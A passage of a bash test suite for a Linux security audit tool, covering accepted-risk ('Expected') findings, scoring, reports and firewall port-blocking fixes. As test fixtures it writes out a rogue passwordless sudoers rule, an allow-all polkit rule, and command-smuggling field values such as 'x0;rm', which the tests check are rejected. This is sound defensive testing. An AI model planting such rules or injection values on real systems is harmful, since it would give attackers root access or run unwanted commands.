        _feature_detect() { [[ "$1" == remote_play ]] && { echo "Steam is installed"; return 0; }; return 1; }
        USE_GAMING=0; USE_STREAMING=0; USE_SSH=0; USE_SHARING=0; USE_DEV=0; _FEATURE_SEEN=()
        KS="$W/exp-state"; rm -rf "$KS"; mkdir -p "$KS"; STATE_DIR="$KS"; KEPT_FILE=""
        ui_msg() { :; }; ui_error() { echo "error: $1" >> "$KS/errors"; }; log() { :; }; write_reports() { :; }
        reset_findings() {
            F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=()
            F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=(); F_EXP_PREV=(); F_EXP_FROM=(); F_EXP_DATE=(); F_EXP_ITEMS=(); F_EXP_FEATS=(); F_EXP_NOTE=()
            CHECK_FAILED=(); CHECK_STATUS=()
        }
        reset_findings
        CHECK_ORDER=(check_firewall check_ssh_server check_listening_services check_sudo)
        CHECK_WEIGHT=(["check_firewall"]=10 ["check_ssh_server"]=10 ["check_listening_services"]=10 ["check_sudo"]=10)
        FINDINGS_FILE=""; CHECKS_RAN=1; FIX_MODE=confirm
        # The old file: a last line without a line break, a bad line.
        printf 'check_firewall\tThe firewall opens # port(s) that nothing uses\t2026-11-12\tSteam Remote Play\t\nbad line\ncheck_other\tSomething\t2026-11-01\t\t' > "$KS/kept"
        chmod 600 "$KS/kept"; cp "$KS/kept" "$KS/kept.orig"
        kept_load
        [[ "$KEPT_FROM" == "$KS/kept" && ${#KEPT[@]} -eq 2 && $KEPT_BAD -eq 1 && "$KEPT_FILE_STATE" == ok ]] && echo "expected-reads-old-kept-file"
        CURRENT_CHECK=check_firewall
        finding low "The firewall opens 3 port(s) that nothing uses" "d" "m" true
        CHECK_STATUS["check_firewall"]=fail
        CURRENT_CHECK=check_ssh_server
        # Not tied to any feature: any problem can be Expected.
        finding medium "SSH accepts passwords" "d" "m" true
        CHECK_STATUS["check_ssh_server"]=fail
        CURRENT_CHECK=check_sudo
        finding high "sudo works without a password" "d" "m" true
        CHECK_STATUS["check_sudo"]=fail
        CHECK_STATUS["check_listening_services"]=pass
        kept_apply
        # Expected keeps its severity and fix, stays in the results, and
        # does not count: firewall 0, SSH 5, sudo 10 of 40 lost = 63.
        [[ "${F_STATE[0]}" == expected && "${F_SEV[0]}" == low && "${F_FIX[0]}" == true && "${CHECK_STATUS["check_firewall"]}" == pass \
           && "$(_score found)" == 63 && "$(_open_count low)" == 0 && "$(kept_count)" == 1 \
           && "$(_finding_state_label 0)" == "Expected since 2026-11-12 (for Steam Remote Play) - not counted" \
           && "$(_report_group 0)" == expected && -z "$(_fix_candidates | grep -x 0)" && "$(_pill_default 0)" == expected ]] && echo "expected-not-scored-still-listed"
        # Mark the SSH problem (no feature involved) Expected: saved at once,
        # in the new file; the old one goes, and its entries come along.
        expected_change add 1
        [[ ! -e "$KS/kept" && -f "$KS/expected" && "$(stat -c %a "$KS/expected")" == 600 ]] \
            && grep -qx $'check_other\tSomething\t2026-11-01\t\t' "$KS/expected" \
            && grep -qx $'check_firewall\tThe firewall opens # port(s) that nothing uses\t2026-11-12\tSteam Remote Play\t' "$KS/expected" \
            && grep -q $'^check_ssh_server\tSSH accepts passwords\t[0-9-]*\t\tmedium$' "$KS/expected" && ! grep -q 'bad line' "$KS/expected" \
            && [[ "${F_STATE[1]}" == expected && "${CHECK_STATUS["check_ssh_server"]}" == pass && "$(_score found)" == 75 ]] && echo "expected-any-problem-migrates-file"
        # Un-mark: it counts at once; its earlier state comes back.
        F_EXP_PREV[1]=skipped
        expected_change drop 1
        [[ "${F_STATE[1]}" == skipped && "${CHECK_STATUS["check_ssh_server"]}" == fail && "$(_score found)" == 63 ]] \
            && ! grep -q 'SSH accepts' "$KS/expected" && grep -q '^check_other' "$KS/expected" && echo "expected-unmark-counts-at-once"
        # Gets worse: marked at MEDIUM, HIGH now: counts again, says why.
        printf 'check_sudo\tsudo works without a password\t2026-11-12\t\tmedium\n' > "$KS/expected"; kept_load
        _kept_unapply; kept_apply
        [[ "${F_STATE[2]}" == open && "$(_finding_state_label 2)" == "Counts again. Changed since you marked it Expected on 2026-11-12: it is HIGH now, and was marked Expected at MEDIUM." ]] \
            && _expectable 2 && echo "expected-worse-counts-again"
        # Items: Expected while every item it reports is marked; a new item
        # counts again and is named; entries of one problem add up.
        reset_findings
        printf 'check_listening_services\t# service(s) can be reached from your network [22/tcp,27036/tcp]\t2026-11-12\tSSH\tmedium\ncheck_listening_services\t# service(s) can be reached from your network [8080/tcp]\t2026-11-20\t\tmedium\n' > "$KS/expected"; kept_load
        CURRENT_CHECK=check_listening_services
        finding medium "2 service(s) can be reached from your network" d m true; finding_keep_key "22/tcp" "8080/tcp"
        finding medium "2 service(s) can be reached from your network" d m true; finding_keep_key "22/tcp" "4444/tcp"
        CHECK_STATUS["check_listening_services"]=fail
        kept_apply
        [[ "${F_STATE[0]}" == expected && "${F_EXP_DATE[0]}" == 2026-11-12 && "${F_EXP_ITEMS[0]}" == "22/tcp,27036/tcp,8080/tcp" ]] && echo "expected-items-add-up"
        [[ "${F_STATE[1]}" == open && "${F_EXP_NOTE[1]}" == *"new: 4444/tcp (Expected: 22/tcp, 27036/tcp, 8080/tcp)." ]] && echo "expected-new-item-counts-again"
        # Choices of a check page: Expected saved, an Expected one
        # un-chosen loses its mark, Fix goes to the fix review.
        reset_findings
        printf 'check_sudo\tsudo works without a password\t2026-11-12\t\tmedium\n' > "$KS/expected"; kept_load
        # shellcheck disable=SC2120
        run_fix_session() { printf '%s\n' "$@" > "$KS/fixrun"; }
        fixable_t() { :; }
        CURRENT_CHECK=check_sudo; finding medium "sudo works without a password" d m true
        CURRENT_CHECK=check_ssh_server; finding medium "SSH accepts passwords" d m true
        CURRENT_CHECK=check_firewall; finding low "Wide zone" d m fixable_t
        CHECK_STATUS=(["check_sudo"]=fail ["check_ssh_server"]=fail ["check_firewall"]=fail)
        kept_apply
        _AC_OFFERED=([0]=1 [1]=1 [2]=1)
        _apply_choices $'0\tnone' $'1\texpected' $'2\tfix' $'9\texpected'
        [[ "${F_STATE[0]}" == open && "${F_STATE[1]}" == expected && "$(cat "$KS/fixrun")" == 2 ]] \
            && grep -q $'^check_ssh_server\tSSH accepts passwords\t[0-9-]*\t\tmedium$' "$KS/expected" \
            && [[ "$(grep -c . "$KS/expected")" == 1 ]] && echo "expected-choices-applied"
        # The item list of a fix: a tick means Expected and is saved; the
        # others are fixed; items not shown stay Expected; a saved item
        # starts ticked the next time.
        reset_findings
        printf 'check_listening_services\t# service(s) can be reached from your network [27036/tcp]\t2026-10-01\t\tmedium\n' > "$KS/expected"; kept_load
        CURRENT_CHECK=check_listening_services
        finding medium "2 service(s) can be reached from your network" d m true; finding_keep_key "22/tcp" "8080/tcp"
        kept_apply
        CURRENT_FINDING=0; todo=()
        ui_checklist() { shift; while [[ $# -ge 3 ]]; do printf '%s=%s\n' "$1" "$3" >> "$KS/list"; [[ "$1" == z\|22/tcp ]] && echo "$1"; shift 3; done; }
        : > "$KS/list"
        expected_pick todo "t" "z|22/tcp" "22/tcp" "22" off "z|8080/tcp" "8080/tcp" "8080" off
        _expected_pending_commit            # as review_fixes does once the fix is applied
        [[ "${todo[*]}" == "z|8080/tcp" ]] \
            && grep -qx $'check_listening_services\t# service(s) can be reached from your network \\[22/tcp,27036/tcp\\]\t2026-10-01\t\tmedium' "$KS/expected" \
            && [[ "$_XP_DIRTY" == 1 && "$(_expected_item_saved 0 22/tcp && echo y)" == y ]] && echo "expected-pick-saves-ticks"
        : > "$KS/list"
        ui_checklist() { shift; while [[ $# -ge 3 ]]; do printf '%s=%s\n' "$1" "$3" >> "$KS/list"; shift 3; done; }
        expected_pick todo "t" "z|22/tcp" "22/tcp" "22" off "z|8080/tcp" "8080/tcp" "8080" off
        _expected_pending_commit
        [[ "$(tr '\n' ' ' < "$KS/list")" == "z|22/tcp=on z|8080/tcp=off " && "${todo[*]}" == "z|22/tcp z|8080/tcp" ]] \
            && grep -qx $'check_listening_services\t# service(s) can be reached from your network \\[27036/tcp\\]\t2026-10-01\t\tmedium' "$KS/expected" \
            && echo "expected-pick-preticks-and-untick-drops"
        # Marked Expected at medium, found again at high: it counts, and its
        # item does not start ticked, so confirming the list as it opens
        # leaves the medium mark alone instead of saving it at high. (In a
        # subshell: the port fix below goes on from the list above.)
        ( cp "$KS/expected" "$KS/expected.keep"
        reset_findings
        printf 'check_listening_services\t# service(s) can be reached from your network [22/tcp]\t2026-10-01\t\tmedium\n' > "$KS/expected"; kept_load
        CURRENT_CHECK=check_listening_services
        finding high "1 service(s) can be reached from your network" d m true; finding_keep_key "22/tcp"
        kept_apply
        CURRENT_FINDING=0; todo=()
        ui_checklist() { shift; while [[ $# -ge 3 ]]; do [[ "$3" == on ]] && printf '%s\n' "$1"; shift 3; done; return 0; }
        expected_pick todo "t" "z|22/tcp" "22/tcp" "22" off
        xw_keys=${#_XP_P_KEYS[@]}
        _expected_pending_drop
        [[ "${F_STATE[0]}" == open && "${todo[*]}" == "z|22/tcp" && "$xw_keys" == 0 ]] \
            && ! _expected_item_saved 0 22/tcp \
            && grep -qx $'check_listening_services\t# service(s) can be reached from your network \\[22/tcp\\]\t2026-10-01\t\tmedium' "$KS/expected" \
            && echo "expected-worse-not-preticked"
          cp "$KS/expected.keep" "$KS/expected" )
        kept_load
        # Unused port entries (_fix_stale_entries): every one but the
        # Expected one is removed from its zone, now and saved, with no
        # reload; the undo adds them back.
        ( _fwr_run() { printf 'S\tengine\tnft\t\nS\tfirewalld\trunning\t2.5.2\tnftables\tFedoraWorkstation\nE\tdevzone\t8000/tcp\tstale\t\nE\tdevzone\t8080/tcp\tstale\t\n'; }
          _fwr_gate_narrow() { printf 'ok\tnarrow\n'; }
          ui_checklist() { shift; while [[ $# -ge 3 ]]; do [[ "$1" == 8080/tcp ]] && echo "$1"; shift 3; done; }
          apply_change() { printf '%s\n--\n%s\n' "$1" "$2" > "$KS/ports-fix.txt"; }
          _fwr_reset
          _fix_stale_entries "devzone|8000/tcp|nothing listening now|port" "devzone|8080/tcp|nothing listening now|port"
          _expected_pending_commit
          grep -qF -- '{ _fz_c1=1; _fc --zone=devzone --remove-port=8000/tcp; }' "$KS/ports-fix.txt" \
              && grep -qF -- '{ _fz_c2=1; _fc --permanent --zone=devzone --remove-port=8000/tcp; }' "$KS/ports-fix.txt" \
              && grep -qF -- '--zone devzone --removed port:8000/tcp --closed 8000/tcp' "$KS/ports-fix.txt" \
              && grep -qx '_fc --permanent --zone=devzone --add-port=8000/tcp || true' "$KS/ports-fix.txt" \
              && ! grep -q '8080' "$KS/ports-fix.txt" && ! grep -q -- '--reload' "$KS/ports-fix.txt" && bash -n <(sed '/^--$/d' "$KS/ports-fix.txt") \
              && _expected_item_saved 0 8080/tcp && echo "unused-entries-removed-except-expected" )
        apply_change() { printf '%s\n--\n%s\n' "$1" "$2" > "$KS/ports-fix.txt"; }
        # Everything ticked: nothing to block (the ticks are kept).
        ui_checklist() { shift; while [[ $# -ge 3 ]]; do echo "$1"; shift 3; done; }
        : > "$KS/ports-fix.txt"
        ! fix_close_ports "FedoraWorkstation|3000/tcp|node|reject" && [[ ! -s "$KS/ports-fix.txt" ]] && echo "ports-all-expected-nothing-blocked"
        # The port fix now: every port but the Expected one gets a reject
        # rule in this tool's policy bsc-block (made the first time), the
        # helper checks again inside the script, and the undo takes exactly
        # those rules out again (firewall-cmd only, no reload).
        ( fwr_fake open
          _listeners() { printf 'tcp\t0.0.0.0\t3000\tnode\t4000\ntcp\t0.0.0.0\t8080\tjellyfin\t5\n'; }
          ui_checklist() { shift; while [[ $# -ge 3 ]]; do [[ "$1" == 8080/tcp ]] && echo "$1"; shift 3; done; }
          : > "$KS/ports-fix.txt"; CHANGE_WARN=()
          _fwr_gate() { printf '%s' "$1" > "$KS/gate-mode"; printf 'ok\t%s\n' "$1"; }
          fix_close_ports "3000/tcp|node (pid 4000, unit dev.service)|3000/tcp /usr/bin/node|1" "8080/tcp|jellyfin (pid 5)|8080/tcp /usr/bin/jellyfin|2"
          # There is no bsc-block yet: it is made, with one reload, which is said.
          [[ "$(cat "$KS/gate-mode")" == create && "${CHANGE_WARN[*]}" == *"firewall reload|The first time you block a port, the firewall reloads once"* ]] \
              && echo "first-block-makes-the-policy-and-says-the-reload"
          r=$(_q 'rule port port="3000" protocol="tcp" reject')
          grep -qxF "    _bsc_p1=1; echo p1 >> \"\$_bsc_rec\"; _fc --permanent --policy=bsc-block --add-rich-rule=${r}" "$KS/ports-fix.txt" \
              && grep -qxF "if _bsc_added p1; then _fc --permanent --policy=bsc-block --remove-rich-rule=${r} || true; fi" "$KS/ports-fix.txt" \
              && grep -qF -- '_fwr gate create || exit 1' "$KS/ports-fix.txt" && grep -qF -- '--closed 3000/tcp --before' "$KS/ports-fix.txt" \
              && ! grep -q '8080/tcp\|port=\\"8080' "$KS/ports-fix.txt" && ! grep -q -- '--zone=' "$KS/ports-fix.txt" \
              && bash -n <(sed '/^--$/d' "$KS/ports-fix.txt") ) && echo "ports-blocked-by-policy-except-expected"
        # A port that may be reachable only because of a firewall rule the
        # helper does not read: the finding names the rule (table, chain,
        # handle, what it says), and the fix leaves the port to manual
        # steps, saying why.
        ( FWR_FAKE_EXTRA=$'U\t1\toutside\tinet bsctest\tinput\t7\tct mark 1 accept\n'
          fwr_fake unknown $'zone\tFedoraWorkstation\teth0\tipv4\tany\tport range 1025-65535/tcp (maybe)'
          _listeners() { printf 'tcp\t0.0.0.0\t3000\tnode\t4000\n'; }
          F_SEV=(); F_TITLE=(); F_DETAIL=(); F_AFFECT=(); F_FIX=(); F_AFTER=(); CHECK_NOTE=(); _FEATURE_SEEN=()
          check_listening_services
          [[ "${F_TITLE[0]}" == "1 service(s) can be reached from your network" && -z "${F_FIX[0]}" \
             && "${F_DETAIL[0]}" == *"3000/tcp  node"*": may be reachable: rule 7 in table inet bsctest, chain input (ct mark 1 accept) is outside what this tool reads"* \
             && "${F_DETAIL[0]}" == *"3000/tcp: may be reachable. This PC has firewall rules this tool"*"The fix leaves these ports to manual"* \
             && "${F_AFTER[0]}" == *"3000/tcp: firewall rules this tool does not read, checked by hand (manual)"* ]] \
              && echo "outside-rule-named-in-finding"
          ui_checklist() { :; }
          : > "$KS/ports-fix.txt"; F_FIXNOTE=(); CURRENT_FINDING=0
          ! fix_close_ports "3000/tcp|node (pid 4000)|3000/tcp /usr/bin/node|1" && [[ ! -s "$KS/ports-fix.txt" ]] \
              && [[ "${F_FIXNOTE[0]:-}" == *"left to manual steps: 3000/tcp (it may be reachable: rule 7 in table inet bsctest, chain input (ct mark 1 accept) is outside what this tool reads)"* ]] \
              && echo "outside-rule-fix-left-to-manual" )
        unset -f firewall-cmd
        # A re-check after a fix does not find what is left only of Expected
        # items: the fix is checked as working.
        check_t() { finding medium "2 thing(s)" d m true; finding_keep_key a b; }
        CHECK_TITLE["check_t"]="T"
        printf 'check_t\t# thing(s) [a,b]\t2026-10-01\t\tmedium\n' > "$KS/expected"; kept_load
        [[ "$(_recheck check_t | tr '\n' ' ')" == $'status\tok x:check_t | # thing(s)\ta,b ' ]] && echo "expected-recheck-skips-expected"
        # The report has an "Expected (not counted)" section. (The findings
        # start over, so the dashboard's index of them does too.)
        reset_findings; _CF_READY=0; CURRENT_CHECK=check_sudo
        finding medium "sudo <b>works</b> without a password" d m true; CHECK_STATUS["check_sudo"]=fail
        printf 'check_sudo\tsudo <b>works</b> without a password\t2026-11-12\t\tmedium\n' > "$KS/expected"; kept_load; kept_apply
        # (write_reports is stubbed above: take the real one.)
        eval "$(sed -n '/^write_reports() {/,/^}/p' "$HERE/../lib/report.sh")"
        RUN_ID=exptest; RUN_LOG="$KS/log"; REPORT_DIR=""; DESKTOP_USER=""; compute_score; update_score_now
        write_reports
        grep -q '^## Expected (not counted)$' "$REPORT_MD" && grep -qF -- '- [MEDIUM] sudo \<b>works\</b> without a password (sudo rules; Expected since 2026-11-12 - not counted)' "$REPORT_MD" \
            && grep -q '<h2 id="expected">Expected (not counted)</h2>' "$REPORT_HTML" && grep -q 'sudo &lt;b&gt;works' "$REPORT_HTML" \
            && grep -q 'href="#expected"' "$REPORT_HTML" && grep -qx 'Every finding is Expected and not counted (see below).' "$REPORT_MD" \
            && ! grep -q 'Nothing to report' "$REPORT_MD" && grep -q 'what is left is Expected and not counted' "$REPORT_HTML" && echo "expected-report-section"
        write_reports() { :; }
        # The history comparison: an Expected problem is neither resolved
        # nor new.
        mkdir -p "$KS/history"; RUN_ID=exp2
        printf '{"check_id": "check_sudo", "title": "sudo <b>works</b> without a password", "status": "medium", "evidence": "", "time": "x"}\n' > "$KS/history/findings-exp1.jsonl"
        compute_delta
        [[ ${#DELTA_GONE[@]} -eq 0 && ${#DELTA_NEW[@]} -eq 0 ]] && echo "expected-not-resolved-not-new"
        # A check that got only part of the way: what it did not look at is
        # not "resolved", and not "new" in the next full check-up.
        (
            STATE_DIR="$KS/part"; mkdir -p "$KS/part/history"
            full() { finding low "one" d m; finding low "two" d m; }
            half() { finding low "one" d m; mark_partial "a file"; }
            none() { mark_partial "a file"; }
            run_() { reset_findings; CHECK_FAILED=(); CHECK_SKIPPED=(); CHECK_ERRORS=(); RUN_ID="$1"; FINDINGS_FILE="$KS/part/history/findings-$1.jsonl"
                     eval "check_t() { $2; }"; _run_check check_t > /dev/null; compute_delta; printf '%s:%s:%s ' "$1" "${#DELTA_GONE[@]}" "${#DELTA_NEW[@]}"; }
            out=$(run_ r1 full; run_ r2 half; run_ r3 full; run_ r4 none; run_ r5 full; run_ r6 'finding low "one" d m; false; true'; run_ r7 full; run_ r8 'finding low "one" d m')
            [[ "$out" == "r1:0:0 r2:0:0 r3:0:0 r4:0:0 r5:0:0 r6:0:0 r7:0:0 r8:1:0 " ]] && echo "partial-not-resolved-not-new" || echo "partial: $out"
        )
        # Settings: every entry is listed, also one no problem matches, and
        # one can be removed there.
        printf 'check_sudo\tsudo <b>works</b> without a password\t2026-11-12\t\tmedium\ncheck_other\tSomething #\t2026-11-01\t\t\n' > "$KS/expected"; kept_load
        _expected_rows
        [[ ${#_XR_ORDER[@]} -eq 2 && "${_XR_TITLE[x0]}" == "Something …" && "${_XR_CHECK[x0]}" == "Unknown check (check_other)" \
           && "${_XR_TITLE[x1]}" == "sudo <b>works</b> without a password" && "${_XR_STATUS[x1]}" == "Expected: it does not lower the score in this check-up." ]] \
            && python3 -I -c 'import json,sys; r=json.loads(sys.argv[1]); assert [x["id"] for x in r]==["x0","x1"] and r[1]["since"]=="2026-11-12"' "$(_expected_rows_json)" \
            && echo "expected-settings-rows"
        # Built once while nothing changes (Settings asks for the rows twice
        # per window), again when the entries change.
        _XR_STATUS[x0]=cached; _expected_rows
        xk=$'check_other\tNew'
        [[ "${_XR_STATUS[x0]}" == cached ]] && KEPT["$xk"]=$'2026-11-02\t\t' && _expected_rows && [[ ${#_XR_ORDER[@]} -eq 3 ]] \
            && unset 'KEPT[$xk]' && _expected_rows && [[ ${#_XR_ORDER[@]} -eq 2 && "${_XR_STATUS[x0]}" != cached ]] && echo "expected-rows-built-once"
        # Built again when a finding's items or check change (the state
        # line says "Remembered for its fix" only for a finding without items).
        _XR_STATUS[x0]=cached; F_KEYX[0]="${F_KEYX[0]:-}x"; _expected_rows
        [[ "${_XR_STATUS[x0]}" != cached ]] && _XR_STATUS[x0]=cached && F_KEYX[0]="${F_KEYX[0]%x}" && _expected_rows \
            && [[ "${_XR_STATUS[x0]}" != cached ]] && _XR_STATUS[x0]=cached && c0="${F_CHECK[0]}" && F_CHECK[0]=check_other_x && _expected_rows \
            && [[ "${_XR_STATUS[x0]}" != cached ]] && F_CHECK[0]="$c0" && _expected_rows && echo "expected-rows-key-has-items-and-check"
        # Also when the same items move to another finding (index).
        kx=("${F_KEYX[@]}")
        F_KEYX=([0]="q"); _expected_rows; _XR_STATUS[x0]=cached; F_KEYX=([5]="q"); _expected_rows
        [[ "${_XR_STATUS[x0]}" != cached ]] && echo "expected-rows-key-has-indexes"
        F_KEYX=("${kx[@]}"); _expected_rows
        expected_remove_rows x1 x99 'x0;rm'
        [[ "$(cat "$KS/expected")" == $'check_other\tSomething #\t2026-11-01\t\t' && "${F_STATE[0]}" == open ]] && echo "expected-settings-remove"
        [[ "$(_settings_answer '{"action":"save","theme":"dark","update_check":false,"extra_sigs":true,"remove_expected":["x1","x0","x1"]}' | tr '\n' ' ')" == "dark 0 1 save x1 x0 " ]] \
            && [[ "$(_settings_answer '{"action":"save","theme":"dark","update_check":false,"extra_sigs":false}')" == "dark 0 0 save" ]] \
            && ! _settings_answer '{"action":"save","theme":"dark","update_check":false,"extra_sigs":false,"remove_expected":["e1"]}' \
            && ! _settings_answer '{"action":"save","theme":"dark","update_check":false,"extra_sigs":false,"remove_expected":"x1"}' \
            && python3 -I -c 'import json,sys; d=json.loads(sys.argv[1]); assert d["extra_sigs"] in ("0","1") and isinstance(d["expected"], list)' "$(_settings_input)" \
            && echo "expected-settings-answer-checked"
        # A file that is a link, or not root's, is not used and never written.
        rm -f "$KS/expected"; ln -s "$W/elsewhere" "$KS/expected"; kept_load
        [[ "$KEPT_FILE_STATE" == locked ]] && ! _kept_save "x" && [[ ! -e "$W/elsewhere" ]] && echo "expected-symlink-refused"
        rm -f "$KS/expected"; printf 'check_sudo\tx\t\t\t\n' > "$KS/expected"; chown nobody "$KS/expected" 2>/dev/null || chown 65534 "$KS/expected"
        cp "$KS/expected" "$KS/expected.before"; kept_load
        [[ "$KEPT_FILE_STATE" == locked && ${#KEPT[@]} -eq 0 ]] && ! expected_change add 0 2>/dev/null && cmp -s "$KS/expected" "$KS/expected.before" && echo "expected-not-root-locked"
        rm -f "$KS/expected"; kept_load
        ! _kept_save $'check_x\t\t\t\t' && ! _kept_save $'Check\tk\t\t\t' && ! _kept_save $'check_x\tk\t\t\trm' && ! _kept_save $'check_x\tk\t\t' \
            && [[ ! -e "$KS/expected" ]] && _kept_save $'check_x\tk\t\t\t' && echo "expected-save-validates-lines"
        [[ "$(_dashboard_answer '{"action":"keep"}')" == keep ]] && echo "dashboard-keep-action"
        # Which processes the ports belong to: a Flatpak app (its cgroup or
        # its .flatpak-info), a systemd unit.
        mkdir -p "$KS/fx/proc/41/root" "$KS/fx/proc/42" "$KS/fx/proc/43"
        printf '0::/user.slice/user-1000.slice/user@1000.service/app.slice/app-flatpak-org.example.Game-2211.scope\n' > "$KS/fx/proc/41/cgroup"
        printf '[Application]\nname=org.example.Real\n' > "$KS/fx/proc/41/root/.flatpak-info"
        printf '0::/system.slice/jellyfin.service\n' > "$KS/fx/proc/42/cgroup"
        printf '0::/user.slice/user-1000.slice/user@1000.service/app.slice/app-flatpak-org.example.Game-2211.scope\n' > "$KS/fx/proc/43/cgroup"
        ( AUDIT_ROOT="$KS/fx"
          [[ "$(_proc_what 41)" == "says Flatpak app org.example.Real" && "$(_proc_what 43)" == "says Flatpak app org.example.Game" \
             && "$(_proc_what 42)" == "unit jellyfin.service" && -z "$(_proc_what 44)" && -z "$(_proc_what '1;x')" \
             && "$(_proc_label node 42)" == "node (pid 42, unit jellyfin.service)" ]] ) && echo "port-process-named"
    )

    # Expected: a problem about several things (sudo
    # rules, infected files, ...) is Expected only for the things it had; a
    # port blocked by a reject rule is closed; what a process says about
    # itself is read with care; ticks are saved only for an applied fix;
    # entries of earlier versions carry over.
    (
        _feature_detect() { return 1; }
        USE_GAMING=0; USE_STREAMING=0; USE_SSH=0; USE_SHARING=0; USE_DEV=0; _FEATURE_SEEN=()
        KS="$W/exp2-state"; rm -rf "$KS"; mkdir -p "$KS"; STATE_DIR="$KS"; KEPT_FILE=""
        ui_msg() { :; }; ui_error() { :; }; log() { :; }; write_reports() { :; }
        reset_findings() {
            F_SEV=(); F_CHECK=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_STATE=(); F_NOW=(); F_AFTER=(); F_WARN=()
            F_VERIFY=(); F_RECHECK=(); F_AFFECT=(); F_KEYX=(); F_EXP_PREV=(); F_EXP_FROM=(); F_EXP_DATE=(); F_EXP_ITEMS=(); F_EXP_FEATS=(); F_EXP_NOTE=()
            CHECK_FAILED=(); CHECK_STATUS=()
        }
        CHECK_ORDER=(check_sudo check_accounts check_listening_services check_deep_suid)
        CHECK_WEIGHT=(["check_sudo"]=10 ["check_accounts"]=10 ["check_listening_services"]=10 ["check_deep_suid"]=10)
        FINDINGS_FILE=""; CHECKS_RAN=1; FIX_MODE=confirm
        # 1. One finding per sudo rule, all with the same title: marking one
        # Expected does not hide a rule added later.
        SR="$W/exp2-sudo"; rm -rf "$SR"; mkdir -p "$SR/etc/sudoers.d"
        printf 'backup ALL=(root) NOPASSWD: ALL\n' > "$SR/etc/sudoers.d/backup"
        sudo_run() { reset_findings; AUDIT_ROOT="$SR"; CURRENT_CHECK=check_sudo; check_sudo; AUDIT_ROOT="$FX"; CURRENT_CHECK=""
                     CHECK_STATUS["check_sudo"]=fail; kept_load; kept_apply; }
        sudo_run
        expected_change add 0
        printf 'evil ALL=(ALL) NOPASSWD: ALL\n' > "$SR/etc/sudoers.d/zz"
        sudo_run
        [[ ${#F_TITLE[@]} -eq 2 && "${F_TITLE[0]}" == "${F_TITLE[1]}" && "${F_STATE[0]}" == expected && "${F_STATE[1]}" == open \
           && "${F_EXP_NOTE[1]}" == *"new: /etc/sudoers.d/zz: evil ALL=(ALL) NOPASSWD: ALL"* ]] && echo "expected-same-title-new-rule-counts"
        # Numbers in names stay: player1 Expected is not player2.
        reset_findings; : > "$KS/expected"; kept_load
        CURRENT_CHECK=check_accounts
        finding high "Account 'player1' has no password" d m; finding high "Account 'player2' has no password" d m
        finding medium "The system image is 40 days old" d m
        CHECK_STATUS["check_accounts"]=fail; kept_apply
        expected_change add 0 2
        reset_findings; CURRENT_CHECK=check_accounts
        finding high "Account 'player2' has no password" d m; finding high "Account 'player1' has no password" d m
        finding medium "The system image is 41 days old" d m
        CHECK_STATUS["check_accounts"]=fail; kept_apply
        [[ "${F_STATE[0]}" == open && "${F_STATE[1]}" == expected && "${F_STATE[2]}" == expected ]] && echo "expected-names-keep-their-digits"
        # Every problem about several things names them (checked in the code).
        n=0
        grep -q 'finding_keep_key "${rel}: ${rule}"' "$HERE/../checks/accounts.sh" && n=$((n + 1))
        grep -q 'finding_keep_key "${f#"${AUDIT_ROOT:-}"} ($(sha256sum' "$HERE/../checks/accounts.sh" && n=$((n + 1))
        grep -q 'finding_keep_key "${badk\[@\]}"' "$HERE/../checks/deep.sh" && n=$((n + 1))
        grep -q 'finding_keep_key "${fkeys\[@\]}"' "$HERE/../checks/deep.sh" && n=$((n + 1))
        grep -q 'finding_keep_key "${nopass\[@\]}"' "$HERE/../checks/desktop.sh" && n=$((n + 1))
        # The image overrides, run for real: marked Expected, the saved
        # entry names each removed and replaced package.
        ( reset_findings; : > "$KS/expected"; kept_load; IS_OSTREE=1; CURRENT_CHECK=check_layered_packages
          RPMOSTREE_JSON='{"deployments":[{"booted":true,"requested-packages":[],"requested-base-removals":["firefox"],"requested-base-local-replacements":["mesa-dri-drivers-25.1"]}]}'
          check_layered_packages; CHECK_STATUS=(["check_layered_packages"]=fail); kept_apply; expected_change add 0
          grep -qF 'replaced mesa-dri-drivers-25.1' < <(grep -E $'^check_layered_packages\t' "$KS/expected" | grep -F 'removed firefox') ) && n=$((n + 1))
        [[ $n -eq 6 ]] && echo "expected-multi-thing-findings-keyed"
        # One of them run for real: a polkit rule marked Expected is the file
        # with what is in it; changed, it counts again.
        reset_findings; : > "$KS/expected"; kept_load
        SR="$W/exp2-polkit"; rm -rf "$SR"; mkdir -p "$SR/etc/sudoers.d" "$SR/etc/polkit-1/rules.d"
        printf 'polkit.addRule(function(a, s) { return polkit.Result.YES; });\n' > "$SR/etc/polkit-1/rules.d/49-all.rules"
        sudo_run; expected_change add 0
        sudo_run; pk1="${F_STATE[0]:-}"
        printf 'polkit.addRule(function(a, s) { if (s.isInGroup("wheel")) return polkit.Result.YES; });\n' > "$SR/etc/polkit-1/rules.d/49-all.rules"
        sudo_run
        [[ "$pk1" == expected && ${#F_TITLE[@]} -eq 1 && "${F_TITLE[0]}" == "A polkit rule approves admin actions without asking" \
           && "${F_STATE[0]}" == open && "${F_EXP_NOTE[0]}" == *"new: /etc/polkit-1/rules.d/49-all.rules ("* ]] && echo "expected-multi-thing-finding-run"

        # 3. .flatpak-info only for a Flatpak scope, only a plain file, never
        # a pipe (no hang) or a link; what a process says is marked as such.
        mkdir -p "$KS/fx3/proc/45/root" "$KS/fx3/proc/46/root" "$KS/fx3/proc/47/root"
        printf '0::/system.slice/jellyfin.service\n' > "$KS/fx3/proc/45/cgroup"
        printf '[Application]\nname=org.evil.App\n' > "$KS/fx3/proc/45/root/.flatpak-info"
        printf '0::/user.slice/user-1000.slice/user@1000.service/app.slice/app-flatpak-org.a.B-7.scope\n' > "$KS/fx3/proc/46/cgroup"
        mkfifo "$KS/fx3/proc/46/root/.flatpak-info"
        printf '0::/user.slice/user-1000.slice/user@1000.service/app.slice/app-flatpak-org.a.C-7.scope\n' > "$KS/fx3/proc/47/cgroup"
        printf '[Application]\nname=org.evil.Link\n' > "$KS/fx3/linked"; ln -s "$KS/fx3/linked" "$KS/fx3/proc/47/root/.flatpak-info"
        mkdir -p "$KS/fx3/proc/48"; printf '0::/user.slice/user-1000.slice/user@1000.service/app.slice/my-thing.service\n' > "$KS/fx3/proc/48/cgroup"
        # (A reader stuck on the pipe is let go after 20 s: too late.)
        ( sleep 20; : > "$KS/fx3/proc/46/root/.flatpak-info" ) & wd=$!
